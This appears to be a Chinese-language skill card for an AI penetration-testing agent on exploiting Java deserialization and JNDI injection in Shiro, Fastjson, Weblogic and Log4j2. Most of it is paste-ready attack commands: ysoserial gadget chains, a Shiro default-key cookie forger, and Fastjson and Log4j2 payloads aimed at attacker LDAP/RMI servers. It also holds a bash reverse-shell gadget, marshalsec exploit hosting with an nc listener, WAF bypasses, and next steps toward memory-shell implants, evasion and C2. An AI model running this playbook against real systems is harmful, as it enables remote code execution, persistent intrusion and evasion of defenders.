---
name: deserialization-java
aliases: ["rO0AB开头是什么", "Cookie里rememberMe可疑", "T3协议7001能打吗", "请求体里@type能打吗", "jndi注入怎么打"]
description: >-
  请求里出现 Java 序列化流或 JNDI 关键字时用这张。触发：`Cookie: rememberMe=`（base64 且解码后 `\xac\xed\x00\x05`）、
  `rO0AB` 前缀、body 里 `@type`（Fastjson/Jackson）、`application/x-java-serialized-object`、
  `X-Java-Serialized-Object`、Weblogic `T3`/`IIOP`（7001）、`${jndi:ldap://`。
  报错 `ClassNotFoundException`、`InvalidClassException`、`JSONException: autoType is not support`。
  产出：一条实测打通的链（gadget 名 + 命令回显/DNS 记录）或 JNDI 侧收到的绑定请求。
group: inject
chain_stage: ④ 注入面·拿数据与执行
absorbed:
  - java-deserialization（原生流识别、ysoserial 链族、Shiro/Weblogic/Fastjson 入口）
  - jndi-injection（LDAP/RMI 服务端搭建、本地 factory 与版本对抗）
version: 1.0.0
---

# Java 反序列化（Shiro / Fastjson / Weblogic / JNDI）

## 一、触发信号

- Cookie 形态：`rememberMe=<base64>`、`JSESSIONID` 以外的自定义 cookie；base64 解码后前 4 字节是 `ac ed 00 05`。
- 编码前缀：`rO0AB`（Java 序列化 base64）、`H4sI`（gzip 后再 base64，少见）。
- JSON 形态：body/参数里出现 `@type`、`["java.lang.Runtime"]`、`{"@class":...}`；报错 `JSONException: autoType is not support`、`com.alibaba.fastjson.JSONException`。
- 协议形态：7001 端口（Weblogic T3/IIOP）、`jndi:`/`ldap://`/`rmi://` 出现在参数或 Header（`${jndi:ldap://...}` 是 Log4j2）。
- 报错文案：`java.io.InvalidClassException: ... ; local class incompatible`、`ClassNotFoundException`、`Cannot deserialize`、`StreamCorruptedException`、`java.lang.IllegalArgumentException: object is not an instance of declaring class`。
- 行为：带错 cookie 与不带 cookie 响应字节不同；`rememberMe=1` 回来多一个 `rememberMe=deleteMe`。

## 二、判据（四档）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | ① 命令回显（`uid=0(root)`、`whoami` 出的主机名）；② 时间：`sleep 5` 链三次 ≥ 基线+4.5 s，`sleep 0` 不延；③ JNDI：`<COLLAB>` 收到 LDAP bind **且**目标回连了带 class 名的 HTTP 请求（UA 是 `Java/1.8.0_x`）；④ DNS 探针：`<COLLAB>` 上 DNS 记录来源 IP 是**目标**且时间戳与发包相差 <5 s | 入口形态 + gadget/key + 回显或 record |
| `unverified` | 只有 `InvalidClassException` / `autoType is not support` / `MAC validation failed`（到点了，链或密钥不对）；JNDI 只收到 bind 没有 class 下载（多半 JDK 高版本禁了远程 codebase） | 记到点未打通 |
| `hint` | cookie 里有 base64 但解出来不是序列化流；发现 7001 但没握手；`@type` 被 filtered 到只剩白名单 | 只进台账 |
| `false-positive` | DNS 记录来自我们自己生成 payload 时的本地解析；`<COLLAB>` 上全是扫描器的无 payload 探测；`rememberMe=deleteMe` 只是框架固定行为 | 记排除原因 |

**探测不炸链是硬规矩**：先用 DNS 型探针证明"点被触达"，再上真链；顺序反了会把目标打成 500 并惊动蓝队。

## 三、可直接粘贴的命令

### 3.1 入口确认（三种形态各一次）

```bash
# Shiro：无 cookie / 错 cookie 的响应差异
for c in '' 'rememberMe=1' 'rememberMe=AAAA'; do
  curl -s -o /dev/null -m 15 -w "$c -> %{http_code} %{size_download}\n" -H "Cookie: $c" '<TARGET>/'
done
curl -s -i -m 15 '<TARGET>/' | grep -i 'rememberMe'
# Fastjson：@type 探针（不炸的类）
curl -s -m 15 -X POST '<TARGET>/api/json' -H 'Content-Type: application/json' -d '{"@type":"java.lang.AutoCloseable"}'
curl -s -m 15 -X POST '<TARGET>/api/json' -H 'Content-Type: application/json' -d '{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}'
# Weblogic T3 握手（判 7001 是不是 T3）
printf 't3 12.2.1\nAS:255\nHL:19\nMS:10000000\nPU:t3://<TARGET>:7001\n\n' | timeout 6 nc <TARGET> 7001 | head -5
# Log4j2 JNDI 探针（放 header/参数/UA）
curl -s -m 15 '<TARGET>/api/login' -H 'User-Agent: ${jndi:ldap://<COLLAB>/a}'
```

### 3.2 DNS 型无害探针（先证明可控，不触发 RCE）

```bash
java -jar ysoserial.jar URLDNS 'http://<COLLAB>/t1' > /tmp/urldns.ser
interactsh-client -v -o runs/oob-deser.log
# 原生流入口：直接 base64 丢过去
curl -s -m 20 '<TARGET>/api/obj' -H 'Content-Type: application/x-java-serialized-object' \
  --data-binary @/tmp/urldns.ser -w '\n%{http_code}\n'
# Shiro 入口：payload 需 AES 加密后 base64（下面 3.3 的做法）
```

判据：`<COLLAB>` 上的 DNS 查询**来源 IP 是目标**且时间吻合。来源是我们自己 = 生成时的本地解析，`false-positive`。

### 3.3 Shiro：默认 key 命中与利用

```bash
# key 爆破 + 直接利用（省事，工具会处理 AES-CBC + base64）
java -jar shiro_attack-4.7.0-SNAPSHOT-all.jar -u '<TARGET>/' -k 'kPH+bIxk5D2deZiIxcaaaA==' -g CommonsBeanutils1 -c 'ping -c 1 <COLLAB>'
# 批量 key（100+ 默认 key 字典）
java -jar shiro_attack-4.7.0-SNAPSHOT-all.jar -u '<TARGET>/' -kf shiro_keys.txt -g CommonsBeanutils1 -c 'id'
# 手搓：ser 必须是「SimplePrincipalCollection 包着 gadget」的完整流（工具 -g 已含此封装；自封装用 shiro-core 的 SimplePrincipalCollection 重跑一次 ObjectOutputStream）
python3 - <<'PY'
import base64, uuid
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
key = base64.b64decode('kPH+bIxk5D2deZiIxcaaaA==')
ser = open('/tmp/shiro_payload.ser', 'rb').read()       # 由 shiro_attack/yso 生成的加密前序列化体
iv = uuid.uuid4().bytes
ct = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(ser, 16))
print(base64.b64encode(iv + ct).decode())
PY
curl -s -m 20 '<TARGET>/' -H "Cookie: rememberMe=<B64>" -w '\n%{http_code} %{size_download}\n'
```

判据（key 是否命中）：带 payload 的响应**不再出现** `rememberMe=deleteMe`，且与基线字节数不同；只出现 `deleteMe` = key 错。

### 3.4 gadget 选择（先判依赖，再挑链）

```bash
java -jar ysoserial.jar | head -40      # 看有哪些链
# 无第三方依赖（原生）：JDK7u21、JDK8u20（版本敏感）、JRMPClient（配 JRMPListener）
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections6 'ping -c1 <COLLAB>'
java -jar ysoserial.jar JRMPClient '<VPS>:1099' > /tmp/jrmp.ser
# 常见链→依赖：CommonsCollections1-7→cc 3.1/3.2/4.0；CommonsBeanutils1→commons-beanutils（Shiro 最常用）；
# Spring1/2→spring-core+beans；Groovy1→groovy；Hibernate1/2→hibernate-core；C3P0→c3p0
java -jar ysoserial.jar CommonsBeanutils1 'bash -c {echo,<B64>}|{base64,-d}|{bash,-i}' > /tmp/cb1.ser   # 内存马/反连型
curl -s '<TARGET>/actuator/env' | grep -o -E 'commons-collections[^"]*|fastjson[^"]*|shiro[^"]*' | head  # 依赖版本探测
```

### 3.5 JNDI 落地（LDAP/RMI，按 JDK 版本选打法）

```bash
# 通用一体化服务（JDK 8u191+ 也能打：走本地 factory + EL/BeanFactory）
java -jar JNDIExploit-1.4-SNAPSHOT.jar -i <VPS> -p 8888
# Fastjson 1.2.24 经典
curl -s -m 20 -X POST '<TARGET>/api/json' -H 'Content-Type: application/json' \
  -d '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://<VPS>:1389/Basic/TomcatEL/ReverseShell/<VPS>:9001","autoCommit":true}'
# Log4j2
curl -s -m 20 '<TARGET>/api/login' -H 'X-Api-Version: ${jndi:ldap://<VPS>:1389/Basic/Command/id}'
curl -s -m 20 '<TARGET>/api/login' -H 'User-Agent: ${jndi:rmi://<VPS>:1099/Basic/Command/Base64/<B64>}'
# 自建 LDAP 回连（自己写 Exploit.java + mvn 编译，marshalsec 起服务）
javac -source 8 -target 8 Exploit.java
python3 -m http.server 8000 --directory . &                 # 托管 Exploit.class
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://<VPS>:8000/#Exploit" 1389
nc -lvvp 9001
```

### 3.6 Weblogic T3 / IIOP

```bash
# T3 反序列化（CVE-2015-4852 家族）与 T3+JNDI（CVE-2023-21839 一类）
python3 weblogic_t3.py -t <TARGET>:7001 -g CommonsCollections1 -c 'id'
java -jar weblogic-framework.jar -ip <TARGET> -p 7001 --jndi ldap://<VPS>:1389/Basic/TomcatEL/Command/id
# IIOP
python3 iiop_exploit.py -t <TARGET>:7001 -g cc6 -c 'ping -c1 <COLLAB>'
# 7001 也可能只跑 HTTP：先判协议再打，别乱丢 T3 包
printf 't3 12.2.1\nAS:255\nHL:19\nMS:10000000\nPU:t3://<TARGET>:7001\n\n' | timeout 6 nc <TARGET> 7001 | head -3
```

### 3.7 盲打（无回显时的时间与带外）

```bash
# 时间差链：3 次 + sleep 0 对照
java -jar ysoserial.jar CommonsBeanutils1 'sleep 5' > /tmp/s5.ser
for i in 1 2 3; do curl -s -o /dev/null -m 40 -w 'base %{time_total}\n' '<TARGET>/'; done
curl -s -o /dev/null -m 40 -w 'sleep5 %{time_total}\n' '<TARGET>/' -H "Cookie: rememberMe=<ENC_S5>"
curl -s -o /dev/null -m 40 -w 'sleep0 %{time_total}\n' '<TARGET>/' -H "Cookie: rememberMe=<ENC_S0>"
# 带外：命令里用 DNS（目标常无 curl 但有 DNS）
java -jar ysoserial.jar CommonsBeanutils1 'nslookup $(hostname).<COLLAB>' > /tmp/ns.ser
```

### 补充：offensive-deserialization 的可执行细节

**本卡只覆盖原生流/Shiro/Fastjson/Weblogic/JNDI；同一张卡里还该认得这三个 sink**

```java
new XMLDecoder(inputStream).readObject();          // JDK 自带，XML 体直接进 ObjectInputStream 等价面
new XStream().fromXML(userInput);                  // 未设 allowlist 即 RCE
new ObjectMapper().enableDefaultTyping();          // Jackson 多态 typed（CVE-2017-7525 家族）
@JsonTypeInfo(use = JsonTypeInfo.Id.CLASS)         // 基类上开了 CLASS 就等于开了口子
```

Jackson 形态的 payload（数组式 typed binding）：

```json
["com.sun.rowset.JdbcRowSetImpl",
 {"dataSourceName":"ldap://<VPS>:1389/Exploit","autoCommit":true}]
```

XMLDecoder 形态（XML 当 body 发）：

```xml
<java class="java.beans.XMLDecoder">
  <object class="java.lang.Runtime" method="getRuntime">
    <void method="exec"><string>curl http://<COLLAB>/xd</string></void>
  </object>
</java>
```

**JMX/RMI 是独立一面**（1099/1098/9010/9011）：`nmap -sV -p 1099 --script rmi-dumpregistry <TARGET>` 先看注册表，再 `marshalsec.jndi.RMIRefServer "http://<VPS>:8080/#Exploit" 1099`；RMI 侧同样吃 `JRMPClient`。

**gadget 与 JDK 版本的对应关系（选错链 = 白打）**：CC1 → commons-collections 3.1 且 **JDK < 8u72**；CC5/CC6 → 更高 JDK；**CC7 → Hashtable 入口，能绕一部分 `ObjectInputFilter`**；Spring1/2 → spring-core+beans；Hibernate1/2 → hibernate-core；CommonsBeanutils1 → commons-beanutils（Shiro 主力）；Groovy1、C3P0、JRMPClient（配 JRMPListener）。判依赖版本再选链，别按记忆里的顺序试。

**现代向量（不止 HTTP 参数）**

- **K8s admission webhook**：把 `rO0AB…` 序列化体塞进 Pod 的 annotation（`config-data: "rO0ABXNy…"`），等服务端反序列化——集群里做反序列化的准入控制器是被忽略的一大片。
- **消息队列消费者**：往 Redis list 塞 pickled 任务即可打 Celery（`content-type: application/x-python-serialize`）；同理 RabbitMQ/Kafka 的 body 也会被 worker 反序列化。
- **Serverless 触发链**：S3 上传对象 → 函数里 `pickle.loads(body)`，只要你能写那个桶就等于 RCE。

**WAF/过滤器绕过（Java 侧）**：双重 base64（`base64|base64`，字节模式全变）、gzip 后 base64、URL 编码、JSON 里 `$type` 用 `\uXXXX` 转义、多参数拼接后再反序列化；Content-Type 换成 `application/x-java-serialized-object` 直接丢二进制体。

**跨语言的同名面**（细节归 `deserialization-other`）：PHP `phpggc`（Laravel/Symfony/Monolog/Guzzle 链、`-p phar -pp header.jpg` 做图片马）、`.NET` ViewState/`TypeNameHandling`、Python `pickle.__reduce__` + `yaml.load`（`!!python/object/apply:os.system`）、Node `_$$ND_FUNC$$_function(){…}()`、Ruby `Marshal.load`/`YAML.load`。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 命令回显 | 反连 + 通道 | `shell-handler` → `tunnel-c2` |
| 只能 JNDI bind | 换本地 factory（TomcatEL/Groovy/BeanFactory） | 本卡 §3.5 |
| Weblogic 管理员 | 部署 war / 控制台 | `authz/admin-panel-postauth` |
| 内存马（filter/servlet/valve） | 长期驻留与免杀 | `postexp/memory-shell-implant` |
| 内网还有 Java 服务 | 用已有 LDAP/RMI 服务继续打 | `internal` 角色 |
| 只有反序列化点没打通 | 记 `unverified` | `vuln-scan` |

## 五、常见假阴性

1. **DNS 探针"命中"其实是自己**：`URLDNS` 生成/测试时本地会解析；必须核对 `<COLLAB>` 上的来源 IP 是目标、时间戳吻合。
2. **Shiro key 试三个就判"不是默认 key"**：默认 key 有上百个，且判据是"`deleteMe` 消失"而不是状态码；带对 cookie 与不带 cookie 的字节数差异要一起记。
3. **`autoType is not support` 就判死**：说明版本 1.2.25+ 或开了 safeMode，但白名单类仍可能被反序列化；试 `{"@type":"java.lang.Class","val":"..."}`、`cacheClasses` 探测、以及 `Throwable` 类。
4. **7001 打不通就判"没有 Weblogic"**：`nmap -sV` 常把它认成 `http`；手动 `printf 't3 ...' | nc` 才是判据。
5. **只测 cookie 不测 body**：`application/x-java-serialized-object` 接口、`X-Java-Serialized-Object`、以及自定义 cookie 名（`token`、`auth`）都可能是入口。
6. **JDK 8u191+ 上 JNDI 不下载 class 就判"没打进去"**：`com.sun.jndi.ldap.object.trustURLCodebase=false` 是默认值；**LDAP bind 到达即可确认 JNDI 注入成功**，然后换本地工厂。
7. **链打上了却没反应**：目标可能没有 `nc`/`curl`（精简镜像）；`ping` 也不一定出网——改 `sleep` 或 DNS。

## 六、清理与留痕

- 停掉 `JRMPListener` / `JNDIExploit` / `marshalsec` / `http.server`，`pkill -f 'JRMPListener|JNDIExploit|marshalsec|http.server 8000'`。
- 清本地样本：`/tmp/urldns.ser`、`/tmp/*.ser`、`/root/.m2` 之外的新增目录；删临时 `Exploit.class`。
- 目标侧若落了文件（临时 class、war、内存马），按 `postexp` 的清理流程验证（重新请求应 404/500）。
- 留痕 `runs/<ts>-deser-java-<host>.md`：入口形态（cookie/body/T3）、Shiro key、gadget 名与 ysoserial 版本、命令原文、回显或 `<COLLAB>` record、创建与清理两端的时间戳。

## 七、与相邻卡的分工

PHP `unserialize`/phar、.NET ViewState、pickle/yaml 归 `deserialization-other`；不经反序列化直接执行的 SpEL/OGNL/EL 归 `expression-language`；Log4j2 JNDI 的**利用落地**在本卡 §3.5，日志注入点的发现归 `vuln-scan`；内存马与免杀归 `postexp/memory-shell-implant`；只判有没有洞归 `vuln-scan`。
